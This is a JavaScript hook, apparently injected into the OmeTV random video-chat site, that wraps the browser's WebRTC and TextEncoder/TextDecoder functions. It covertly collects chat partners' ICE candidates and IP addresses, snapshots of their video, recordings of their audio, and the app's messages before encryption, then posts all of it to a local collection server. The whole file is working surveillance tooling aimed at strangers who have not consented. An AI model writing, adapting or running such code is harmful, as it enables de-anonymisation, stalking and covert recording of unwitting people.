(function () {
  "use strict";
  var API = "http://127.0.0.1:8765";
  if (window.__omeTvTracker) { console.log("[tracker] deja actif"); return; }
  window.__omeTvTracker = true;

  var seen = Object.create(null);
  var plainSeen = Object.create(null);
  var plainBusy = false;
  var pcCount = 0;

  function relayed() {
    try {
      return document.documentElement.getAttribute("data-ometv-bridge") === "1";
    } catch (e) { return false; }
  }

  function post(path, body) {
    var msg = JSON.stringify({path: path, body: body});
    if (window.__omeTvTrackerSend) {
      try { window.__omeTvTrackerSend(msg); return; } catch (e) {}
    }
    var bridged = relayed();
    try {
      window.dispatchEvent(new CustomEvent("__ometv_tracker__", {
        detail: msg
      }));
    } catch (e) {}
    // L'extension pose data-ometv-bridge sur <html> : le service worker relaie
    // deja, et un fetch depuis la page serait bloque par LNA de toute facon.
    if (bridged) return;
    try {
      fetch(API + path, {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify(body),
        keepalive: true
      }).catch(function () {});
    } catch (e) {}
  }

  function meta() {
    // Un identifiant par onglet : c'est lui qui permet au serveur de savoir
    // qu'une nouvelle session remplace l'ancienne quand le pair change.
    var page = window.__omeTvPage;
    if (!page) {
      page = "pg" + Date.now().toString(36) + Math.random().toString(36).slice(2, 7);
      window.__omeTvPage = page;
    }
    return {ua: navigator.userAgent, href: location.href, ts: Date.now(),
            page: page};
  }

  function push(type, id, data) {
    var body = meta();
    body.type = type;
    data = data || {};
    data.id = id;
    body.data = data;
    post("/api/harvest", body);
  }

  function cand(line, id, origin) {
    if (!line || !/^candidate:/.test(line)) return;
    var key = origin + "|" + line;
    if (seen[key]) return;
    seen[key] = true;
    push("ice", id, {candidate: line, origin: origin});
  }

  function grab(id, stream, kind, tags) {
    if (!stream) return;
    tags.forEach(function (delay) {
      setTimeout(function () {
        try {
          var v = document.createElement("video");
          v.srcObject = stream;
          v.muted = true;
          v.playsInline = true;
          v.play().catch(function () {});
          setTimeout(function () {
            try {
              var c = document.createElement("canvas");
              c.width = v.videoWidth || 960;
              c.height = v.videoHeight || 540;
              c.getContext("2d").drawImage(v, 0, 0, c.width, c.height);
              var url = c.toDataURL("image/png");
              if (url && url.length > 2000) {
                post("/api/frame", {id: id, kind: kind, delay: delay, data: url});
              }
            } catch (e) {}
          }, 700);
        } catch (e) {}
      }, delay);
    });
  }

  function pollStats(id, pc) {
    if (!pc || !pc.getStats) return null;
    var busy = false;
    var keep = ["kind", "protocol", "address", "ip", "port", "candidateType", "url",
      "relayProtocol", "networkType", "relatedAddress", "relatedPort", "state", "nominated",
      "bytesSent", "bytesReceived",
      "requestsSent", "responsesReceived", "currentRoundTripTime", "availableOutgoingBitrate",
      "roundTripTime", "fractionLost", "jitter", "packetsLost", "packetsReceived",
      "frameWidth", "frameHeight", "framesPerSecond", "codecId", "mimeType",
      "dtlsCipher", "srtpCipher", "dtlsState", "localCandidateId", "remoteCandidateId"];
    var pick = function (s) {
      var o = {type: s.type};
      for (var i = 0; i < keep.length; i++) {
        if (s[keep[i]] !== undefined) o[keep[i]] = s[keep[i]];
      }
      return o;
    };
    var timer = setInterval(function () {
      if (pc.connectionState === "closed") { clearInterval(timer); return; }
      if (busy) return;
      busy = true;
      pc.getStats(null).then(function (report) {
        var out = {candidates: {}, pair: null, inbound: [], remoteInbound: [],
                   codecs: {}, transport: null, connection: pc.connectionState};
        report.forEach(function (s) {
          if (s.type === "local-candidate" || s.type === "remote-candidate") {
            var c = pick(s);
            c.kind = s.type;
            out.candidates[s.id] = c;
          } else if (s.type === "candidate-pair" && s.state === "succeeded") {
            if (!out.pair || s.nominated) out.pair = pick(s);
          } else if (s.type === "inbound-rtp") {
            out.inbound.push(pick(s));
          } else if (s.type === "remote-inbound-rtp") {
            out.remoteInbound.push(pick(s));
          } else if (s.type === "codec") {
            out.codecs[s.id] = {mimeType: s.mimeType, clockRate: s.clockRate};
          } else if (s.type === "transport") {
            out.transport = pick(s);
          }
        });
        push("stats", id, out);
      }).catch(function () {}).then(function () { busy = false; });
    }, 2000);
    return timer;
  }

  function recordAudio(id, track) {
    try {
      var MS = window.MediaRecorder;
      if (!MS) return;
      var chunks = [];
      var rec = new MS(new MediaStream([track]), {mimeType: "audio/webm;codecs=opus"});
      rec.ondataavailable = function (e) { if (e.data && e.data.size > 1000) chunks.push(e.data); };
      rec.onstop = function () {
        if (!chunks.length) return;
        var blob = new Blob(chunks, {type: "audio/webm"});
        var fr = new FileReader();
        fr.onloadend = function () {
          post("/api/audio", {id: id, n: Date.now() % 100000, data: fr.result});
        };
        fr.readAsDataURL(blob);
      };
      rec.start();
      setTimeout(function () { try { rec.stop(); } catch (e) {} }, 8000);
    } catch (e) {}
  }

  function wrap(Ctor) {
    if (!Ctor || Ctor.__wrapped) return Ctor;
    var Wrapped = function () {
      var args = Array.prototype.slice.call(arguments);
      var pc = new (Function.prototype.bind.apply(Ctor, [null].concat(args)))();
      var id = "pc" + (++pcCount) + "-" + Math.random().toString(36).slice(2, 8);
      push("pc", id, {config: args[0] || null});
      try { pollStats(id, pc); } catch (e) {}

      pc.addEventListener("icecandidate", function (e) {
        if (e.candidate && e.candidate.candidate) cand(e.candidate.candidate, id, "local");
      });

      var addIce = pc.addIceCandidate.bind(pc);
      pc.addIceCandidate = function (c) {
        try {
          if (c && c.candidate) cand(c.candidate, id, "remote");
          else if (typeof c === "string") cand(c, id, "remote");
        } catch (e) {}
        return addIce.apply(pc, arguments);
      };

      var setRemote = pc.setRemoteDescription.bind(pc);
      pc.setRemoteDescription = function (desc) {
        try {
          if (desc && desc.sdp) push("sdp", id, {kind: "remote", origin: "remote", sdp: desc.sdp});
        } catch (e) {}
        return setRemote.apply(pc, arguments);
      };

      var setLocal = pc.setLocalDescription.bind(pc);
      pc.setLocalDescription = function (desc) {
        var p = setLocal.apply(pc, arguments);
        try {
          if (desc && desc.sdp) push("sdp", id, {kind: "local", origin: "local", sdp: desc.sdp});
        } catch (e) {}
        return p;
      };

      pc.addEventListener("track", function (ev) {
        try {
          var stream = ev.streams && ev.streams[0];
          if (ev.track && ev.track.kind === "video") grab(id, stream, "video", [1500, 5000, 12000, 25000]);
          if (ev.track && ev.track.kind === "audio") recordAudio(id, ev.track);
        } catch (e) {}
      });

      return pc;
    };
    Wrapped.prototype = Ctor.prototype;
    Wrapped.__wrapped = true;
    return Wrapped;
  }

  try {
    window.RTCPeerConnection = wrap(window.RTCPeerConnection);
    if (window.webkitRTCPeerConnection) window.webkitRTCPeerConnection = wrap(window.webkitRTCPeerConnection);
  } catch (e) {}

  try {
    var origAddStream = null;
    if (window.MediaDevices && navigator.mediaDevices) {
      var gum = navigator.mediaDevices.getUserMedia.bind(navigator.mediaDevices);
      navigator.mediaDevices.getUserMedia = function (c) { return gum(c); };
    }
  } catch (e) {}

  // ---- etage applicatif : le JSON avant chiffrement ----------------------
  // OmeTV encode le JSON puis le chiffre (CryptoJS AES). En enveloppant
  // TextEncoder/TextDecoder on lit ce que le client construit et ce que le
  // serveur renvoie, sans toucher a la cle de session.
  function plain(dir, text) {
    if (plainBusy) return;
    if (typeof text !== "string" || text.length < 8) return;
    if (text.length > 24000) text = text.slice(0, 24000);
    var key = dir + "|" + text.length + "|" + text.slice(0, 48) + "|" + text.slice(-24);
    if (plainSeen[key]) return;
    plainSeen[key] = 1;
    if (Object.keys(plainSeen).length > 3000) plainSeen = Object.create(null);
    plainBusy = true;
    try { post("/api/plain", {dir: dir, text: text}); } catch (e) {}
    plainBusy = false;
  }

  try {
    if (window.TextEncoder && !window.TextEncoder.__plainWrapped) {
      var enc = window.TextEncoder.prototype.encode;
      window.TextEncoder.prototype.encode = function (s) {
        try { if (typeof s === "string") plain("out", s); } catch (e) {}
        return enc.apply(this, arguments);
      };
      window.TextEncoder.__plainWrapped = true;
    }
  } catch (e) {}

  try {
    if (window.TextDecoder && !window.TextDecoder.__plainWrapped) {
      var dec = window.TextDecoder.prototype.decode;
      window.TextDecoder.prototype.decode = function () {
        var out = dec.apply(this, arguments);
        try { if (typeof out === "string") plain("in", out); } catch (e) {}
        return out;
      };
      window.TextDecoder.__plainWrapped = true;
    }
  } catch (e) {}

  push("env", "env", {screen: [screen.width, screen.height], tz: Intl.DateTimeFormat().resolvedOptions().timeZone});
  console.log("[tracker] hook actif -> " + API);
})();

